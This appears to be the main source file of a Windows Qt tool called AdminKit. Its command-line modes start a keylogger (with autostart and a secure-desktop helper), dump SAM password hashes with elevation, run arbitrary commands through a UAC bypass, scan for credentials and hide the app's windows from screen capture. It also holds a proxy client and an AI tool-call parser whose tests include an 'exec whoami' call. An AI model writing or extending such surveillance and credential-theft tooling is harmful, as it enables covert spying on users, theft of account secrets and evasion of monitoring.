#include <QApplication>
#include <QCoreApplication>
#include <QString>
#include <QLatin1String>
#include <QDir>
#include <QFile>
#include <QTimer>
#include <QProcess>
#include <QTcpSocket>
#include <QThread>
#include <QWidget>
#include <cstdio>
#include <windows.h>
#include <iostream>
#include "mainwindow.h"
#include "credscan.h"
#include "stealth.h"
#include "vpn.h"
#include "keylog.h"
#include "samdump.h"
#include "toolcall.h"

// --stealth-selftest: proves that a window created AFTER stealth was enabled
// (a dialog, a message box) is also excluded from capture.
static DWORD ReportAffinityOfPid(DWORD pid, QString &lines)
{
    struct Ctx { DWORD pid; QString *out; int protectedCount; int total; } ctx{pid, &lines, 0, 0};

    EnumWindows(
        [](HWND h, LPARAM lp) -> BOOL {
            auto *c = reinterpret_cast<Ctx *>(lp);
            DWORD p = 0;
            GetWindowThreadProcessId(h, &p);
            if (p != c->pid || GetAncestor(h, GA_ROOT) != h) return TRUE;
            wchar_t cls[128]{};
            GetClassNameW(h, cls, ARRAYSIZE(cls));
            if (!_wcsnicmp(cls, L"IME", 3) || !wcscmp(cls, L"ConsoleWindowClass")) return TRUE;

            DWORD a = 0xDEAD;
            if (!GetWindowDisplayAffinity(h, &a)) a = 0xDEAD;
            ++c->total;
            if (a == 0x11 || a == 0x01) ++c->protectedCount;
            c->out->append(QStringLiteral("  class=%1 affinity=0x%2 visible=%3\n")
                               .arg(QString::fromWCharArray(cls))
                               .arg(a, 0, 16)
                               .arg(IsWindowVisible(h) ? 1 : 0));
            return TRUE;
        },
        reinterpret_cast<LPARAM>(&ctx));

    return (DWORD)((ctx.protectedCount << 16) | (ctx.total & 0xFFFF));
}

int main(int argc, char *argv[])
{
    QStringList args;
    for (int i = 1; i < argc; ++i)
        args << QString::fromLocal8Bit(argv[i]);

    if (args.contains(QStringLiteral("--credscan")))
    {
        QCoreApplication app(argc, argv);
        const QString report = buildCredReport();

        // Приложение собрано как WIN32 (без своей консоли): подключаемся к
        // консоли вызвавшего процесса, иначе вывод просто некуда писать.
        if (AttachConsole(ATTACH_PARENT_PROCESS))
        {
            FILE *f = nullptr;
            freopen_s(&f, "CONOUT$", "w", stdout);
            if (f)
                fwrite(report.toUtf8().constData(), 1,
                       static_cast<size_t>(report.toUtf8().size()), stdout);
            fflush(stdout);
        }

        // Дублируем в файл — так результат виден всегда.
        const QString path = QDir::tempPath() + QStringLiteral("/cred-hygiene.txt");
        QFile out(path);
        if (out.open(QIODevice::WriteOnly | QIODevice::Truncate))
        {
            out.write(report.toUtf8());
            out.close();
        }
        return 0;
    }

    if (args.contains(QStringLiteral("--self-test")) && args.size() >= 2)
    {
        QCoreApplication app(argc, argv);
        Elevator ev;
        QString detail;
        RunResult res;
        const QString cmd = args.value(1);
        bool interactive = args.contains(QStringLiteral("--interactive"));
        bool ok = ev.run(UacMethod::Auto, cmd, interactive, res);
        std::cout << "ok=" << (ok ? 1 : 0)
                  << " elevated=" << (res.elevated ? 1 : 0)
                  << " exit=" << res.exitCode
                  << " pid=" << res.pid << std::endl;
        if (!res.note.isEmpty())
            std::cout << "note=" << res.note.toStdString() << std::endl;
        if (!res.output.trimmed().isEmpty())
            std::cout << "output:\n" << res.output.toStdString() << std::endl;
        return ok ? 0 : 1;
    }

    if (args.contains(QStringLiteral("--vpn-selftest")))
    {
        QCoreApplication app(argc, argv);
        QCoreApplication::setApplicationName("AdminKit");
        QStringList rep;
        int pass = 0, fail = 0;

        const QByteArray vmessJson =
            R"({"v":"2","ps":"VMessTest","add":"vm.example.com","port":"443",)"
            R"("id":"33333333-3333-3333-3333-333333333333","aid":"0","net":"ws",)"
            R"("path":"/vm","host":"vm.example.com","tls":"tls"})";
        const QString vmessUri = QStringLiteral("vmess://") +
                                 QString::fromLatin1(vmessJson.toBase64().constData());
        const QString ssAuth = QStringLiteral("aes-256-gcm:secretpass").toUtf8().toBase64();
        const QString ssUri = QStringLiteral("ss://") +
                              QString::fromLatin1(ssAuth.toUtf8().constData()) +
                              QStringLiteral("@ss.example.com:8388#SSTest");

        struct Case { const char *name; QString uri; };
        const QList<Case> cases = {
            {"vless-ws-tls",
             QStringLiteral("vless://11111111-1111-1111-1111-111111111111@example.com:443"
                            "?type=ws&security=tls&sni=example.com&path=%2Fws&host=example.com"
                            "#VlessWS")},
            {"vless-reality",
             QStringLiteral("vless://22222222-2222-2222-2222-222222222222@1.2.3.4:443"
                            "?type=tcp&security=reality"
                            "&pbk=jNXHt1yRo0vDuchQlIP6Z0ZvjT3KtzVI-T4E7RoLJS0"
                            "&sid=01&fp=chrome&sni=www.microsoft.com"
                            "&flow=xtls-rprx-vision#Reality")},
            {"vless-tcp-none",
             QStringLiteral("vless://44444444-4444-4444-4444-444444444444@5.6.7.8:8080"
                            "?type=tcp&security=none#Plain")},
            {"trojan-ws-tls",
             QStringLiteral("trojan://tpass@trojan.example.com:443?security=tls"
                            "&sni=trojan.example.com&type=ws&path=%2Ft#TrojanWS")},
            {"vmess-ws-tls", vmessUri},
            {"shadowsocks", ssUri},
        };

        const QString xrayExe = VpnManager::instance().binDir() + QStringLiteral("/xray.exe");
        const QString dir = QDir::tempPath();

        for (const Case &c : cases)
        {
            QString err;
            QByteArray json;
            if (!VpnManager::buildConfigJson(c.uri, 10808, 10809, &json, &err))
            {
                rep << QStringLiteral("FAIL %1: parse: %2").arg(c.name, err);
                ++fail;
                continue;
            }

            const QString cfg = dir + QStringLiteral("/vpn_selftest_%1.json")
                                        .arg(QString::fromLatin1(c.name));
            QFile f(cfg);
            f.open(QIODevice::WriteOnly | QIODevice::Truncate);
            f.write(json);
            f.close();

            QProcess x;
            x.setProgram(xrayExe);
            x.setArguments({QStringLiteral("-test"), QStringLiteral("-config"), cfg});
            x.setProcessChannelMode(QProcess::MergedChannels);
            x.start();
            x.waitForFinished(20000);
            const QString out = QString::fromLocal8Bit(x.readAllStandardOutput()).trimmed();
            if (x.exitCode() == 0) {
                rep << QStringLiteral("PASS %1").arg(c.name);
                ++pass;
            } else {
                rep << QStringLiteral("FAIL %1: xray -test: %2").arg(c.name, out);
                ++fail;
            }
        }

        // --- разбор подписок (base64 и plain) ---
        {
            const QString plain = QStringLiteral(
                "vless://11111111-1111-1111-1111-111111111111@a.example.com:443"
                "?type=ws&security=tls#Alpha\n"
                "vless://22222222-2222-2222-2222-222222222222@b.example.com:443"
                "?type=tcp&security=reality"
                "&pbk=jNXHt1yRo0vDuchQlIP6Z0ZvjT3KtzVI-T4E7RoLJS0&sni=www.microsoft.com#Beta\n"
                "trojan://pw@c.example.com:443?security=tls&type=tcp#Gamma\n"
                "не-ссылка-и-должна-игнорироваться\n");

            const QList<ProxyServer> asPlain = VpnManager::parseSubscriptionBody(plain);
            const QList<ProxyServer> asB64 = VpnManager::parseSubscriptionBody(
                QString::fromLatin1(plain.toUtf8().toBase64().constData()));

            if (asPlain.size() == 3 && asB64.size() == 3) {
                rep << QStringLiteral("PASS subscription-parse (plain=%1, base64=%2)")
                           .arg(asPlain.size()).arg(asB64.size());
                ++pass;
            } else {
                rep << QStringLiteral("FAIL subscription-parse: plain=%1 base64=%2")
                           .arg(asPlain.size()).arg(asB64.size());
                ++fail;
            }
        }

        // --- реальный запуск Xray и остановка ---
        {
            ProxyServer srv;
            srv.rawUri = QStringLiteral(
                "vless://44444444-4444-4444-4444-444444444444@5.6.7.8:8080"
                "?type=tcp&security=none#RuntimeTest");
            srv.name = QStringLiteral("RuntimeTest");

            QString err;
            if (VpnManager::instance().startProxyFromServer(srv, &err)) {
                const bool alive = VpnManager::instance().xrayRunning();
                const int port = VpnManager::instance().localSocksPort();
                QThread::msleep(400);
                const bool listening = [port] {
                    QTcpSocket s;
                    s.connectToHost(QStringLiteral("127.0.0.1"), quint16(port));
                    const bool ok = s.waitForConnected(1500);
                    s.abort();
                    return ok;
                }();
                VpnManager::instance().stopXray();
                const bool stopped = !VpnManager::instance().xrayRunning();

                if (alive && listening && stopped) {
                    rep << QStringLiteral("PASS xray-runtime (socks=%1)").arg(port);
                    ++pass;
                } else {
                    rep << QStringLiteral("FAIL xray-runtime: alive=%1 listening=%2 stopped=%3")
                               .arg(alive).arg(listening).arg(stopped);
                    ++fail;
                }
            } else {
                rep << QStringLiteral("FAIL xray-runtime: %1").arg(err);
                ++fail;
            }
        }

        rep << QStringLiteral("SUMMARY pass=%1 fail=%2").arg(pass).arg(fail);        const QString report = rep.join('\n') + '\n';
        QFile r(QDir::tempPath() + QStringLiteral("/adminkit-vpn-selftest.txt"));
        if (r.open(QIODevice::WriteOnly | QIODevice::Truncate)) {
            r.write(report.toUtf8());
            r.close();
        }
        std::cout << report.toStdString();
        return fail == 0 ? 0 : 1;
    }

    if (args.contains(QStringLiteral("--keylog-selftest")))
    {
        QCoreApplication app(argc, argv);
        QCoreApplication::setOrganizationName("StealthIt");
        QCoreApplication::setApplicationName("AdminKit");

        const QString path = QCoreApplication::applicationDirPath() +
                             QStringLiteral("/keylog-selftest.txt");
        QFile::remove(path);

        QString report;
        const bool ok = KeyLog::selfTest(path, &report);

        QFile out(QCoreApplication::applicationDirPath() +
                  QStringLiteral("/keylog-selftest-result.txt"));
        if (out.open(QIODevice::WriteOnly | QIODevice::Truncate))
        {
            out.write(QStringLiteral("ok=%1\n---\n%2\n").arg(ok ? 1 : 0).arg(report).toUtf8());
            out.close();
        }
        return ok ? 0 : 1;
    }

    // Повышенный помощник кейлоггера: только защищённый рабочий стол.
    if (args.contains(QStringLiteral("--keylog-secure")))
    {
        const int i = args.indexOf(QStringLiteral("--keylog-secure"));
        const QString logPath = (i + 1 < args.size()) ? args.at(i + 1)
                                                      : KeyLog::defaultPath();
        const QString evName = (i + 2 < args.size()) ? args.at(i + 2) : QString();
        const unsigned long pid = (i + 3 < args.size()) ? args.at(i + 3).toULong() : 0UL;
        return KeyLog::runSecureOnly(logPath, evName, pid);
    }

    // SAM -> хеши. Запускается повышенным (через помощника или из админского
    // экземпляра), печатает отчёт в stdout, который забирает capture.
    if (args.contains(QStringLiteral("--sam-dump")))
    {
        QCoreApplication app(argc, argv);
        const int i = args.indexOf(QStringLiteral("--sam-dump"));
        const QString dir = (i + 1 < args.size()) ? args.at(i + 1) : SamDump::defaultOutDir();

        QString err;
        const QString rep = SamDump::run(dir, &err);
        const QString body = rep.isEmpty() ? QStringLiteral("[-] ") + err : rep;
        const QByteArray bytes = body.toUtf8();
        fwrite(bytes.constData(), 1, static_cast<size_t>(bytes.size()), stdout);
        fflush(stdout);
        return rep.isEmpty() ? 1 : 0;
    }

    // Разбор сохранённого вывода secretsdump (проверка парсера без админа).
    if (args.contains(QStringLiteral("--sam-parse")))
    {
        QCoreApplication app(argc, argv);
        const int i = args.indexOf(QStringLiteral("--sam-parse"));
        QString text;
        if (i + 1 < args.size())
        {
            QFile f(args.at(i + 1));
            if (f.open(QIODevice::ReadOnly))
                text = QString::fromUtf8(f.readAll());
        }
        const QByteArray bytes = SamDump::parseHashes(text).toUtf8();
        fwrite(bytes.constData(), 1, static_cast<size_t>(bytes.size()), stdout);
        fflush(stdout);
        return 0;
    }

    // Разбор вызовов инструментов: блок ```tool, голый JSON, плоские аргументы.
    if (args.contains(QStringLiteral("--tool-selftest")))
    {
        QCoreApplication app(argc, argv);

        struct Case { const char *in; const char *want; };
        const Case cases[] = {
            { "```tool\n{\"name\":\"listdir\",\"args\":{\"path\":\"C:\\\\\",\"depth\":2}}\n```", "listdir" },
            { "{\"name\": \"list\", \"path\": \".\", \"depth\": 2}", "listdir" },
            { "{\"name\":\"exec\",\"command\":\"whoami\"}", "exec" },
            { "{\"name\":\"Read\",\"args\":{\"path\":\"a.txt\"}}", "readfile" },
            { "обычный ответ без вызова", "" },
        };

        int pass = 0, fail = 0;
        QString rep;
        for (const Case &c : cases)
        {
            QString n;
            QJsonObject a;
            bool saw = false;
            const bool ok = aiParseToolCall(QString::fromUtf8(c.in), n, a, &saw);
            const QString want = QString::fromUtf8(c.want);
            const bool good = want.isEmpty() ? !ok : (ok && n == want);

            rep += QStringLiteral("%1 want=%2 got=%3 args=%4\n")
                       .arg(good ? QStringLiteral("PASS") : QStringLiteral("FAIL"),
                            want.isEmpty() ? QStringLiteral("<none>") : want,
                            ok ? n : QStringLiteral("<none>"),
                            QString::fromUtf8(QJsonDocument(a).toJson(QJsonDocument::Compact)));
            good ? ++pass : ++fail;
        }
        rep += QStringLiteral("SUMMARY pass=%1 fail=%2\n").arg(pass).arg(fail);

        QFile out(QCoreApplication::applicationDirPath() +
                  QStringLiteral("/tool-selftest.txt"));
        if (out.open(QIODevice::WriteOnly | QIODevice::Truncate))
        {
            out.write(rep.toUtf8());
            out.close();
        }
        const QByteArray bytes = rep.toUtf8();
        fwrite(bytes.constData(), 1, static_cast<size_t>(bytes.size()), stdout);
        fflush(stdout);
        return fail == 0 ? 0 : 1;
    }

    QApplication app(argc, argv);
    app.setApplicationName("AdminKit");
    app.setApplicationDisplayName("AdminKit");
    app.setOrganizationName("StealthIt");
    app.setStyle("Fusion");

    // Настройки AI-вкладки хранятся в реестре профиля, ключ — через DPAPI.
    app.setOrganizationDomain("stealthit.local");
    QCoreApplication::setOrganizationName("StealthIt");
    QCoreApplication::setApplicationName("AdminKit");

    if (args.contains(QStringLiteral("--stealth-selftest")))
    {
        MainWindow w;
        w.setStealth(true);
        w.show();

        // A dialog-like top-level window created after stealth was enabled.
        QWidget *late = nullptr;
        QTimer::singleShot(700, [&] {
            late = new QWidget(nullptr, Qt::Dialog);
            late->setWindowTitle(QStringLiteral("late dialog"));
            late->resize(200, 100);
            late->show();
        });

        QTimer::singleShot(1600, [&] {
            QString lines;
            const DWORD r = ReportAffinityOfPid(GetCurrentProcessId(), lines);
            const int total = r & 0xFFFF, prot = (r >> 16) & 0xFFFF;
            QString report = QStringLiteral("windows=%1 protected=%2\n%3")
                                 .arg(total).arg(prot).arg(lines);
            report += QStringLiteral("late_dialog_created=%1\n").arg(late ? 1 : 0);

            // Now disable and confirm the flag is really removed again.
            w.setStealth(false);

            QTimer::singleShot(700, [&, report] {
                QString after;
                const DWORD r2 = ReportAffinityOfPid(GetCurrentProcessId(), after);
                QString full = report;
                full += QStringLiteral("--- after disable ---\nwindows=%1 protected=%2\n%3")
                            .arg(r2 & 0xFFFF)
                            .arg((r2 >> 16) & 0xFFFF)
                            .arg(after);

                const QString path = QDir::tempPath() + QStringLiteral("/adminkit-stealth-selftest.txt");
                QFile f(path);
                if (f.open(QIODevice::WriteOnly | QIODevice::Truncate)) {
                    f.write(full.toUtf8());
                    f.close();
                }
                app.quit();
            });
        });

        return app.exec();
    }

    MainWindow w;

    // --keylog [path]: запуск кейлоггера вместе с AdminKit (для автозапуска).
    if (args.contains(QStringLiteral("--keylog")))
    {
        const int idx = args.indexOf(QStringLiteral("--keylog"));
        QString path = idx + 1 < args.size() ? args.at(idx + 1) : QString();
        if (path.startsWith(QLatin1Char('-')))
            path.clear();
        if (path.isEmpty())
            path = KeyLog::defaultPath();

        QString error;
        if (!KeyLog::start(path, args.contains(QStringLiteral("--keylog-debug")), &error))
        {
            // молча падать нельзя: пишем рядом с exe, чтобы было видно причину
            QFile f(QCoreApplication::applicationDirPath() +
                    QStringLiteral("/keylog-error.txt"));
            if (f.open(QIODevice::WriteOnly | QIODevice::Truncate))
            {
                f.write(QStringLiteral("path=%1\n%2\n").arg(path, error).toUtf8());
                f.close();
            }
        }
    }

    // --stealth: запуск уже невидимым для захвата экрана.
    if (args.contains(QStringLiteral("--stealth")))
    {
        w.setStealth(true);
    }

    w.show();

    // Повторно применяем после появления окна: Windows сбрасывает
    // display affinity при пересоздании HWND.
    if (args.contains(QStringLiteral("--stealth")))
    {
        w.setStealth(true);
    }

    return app.exec();
}

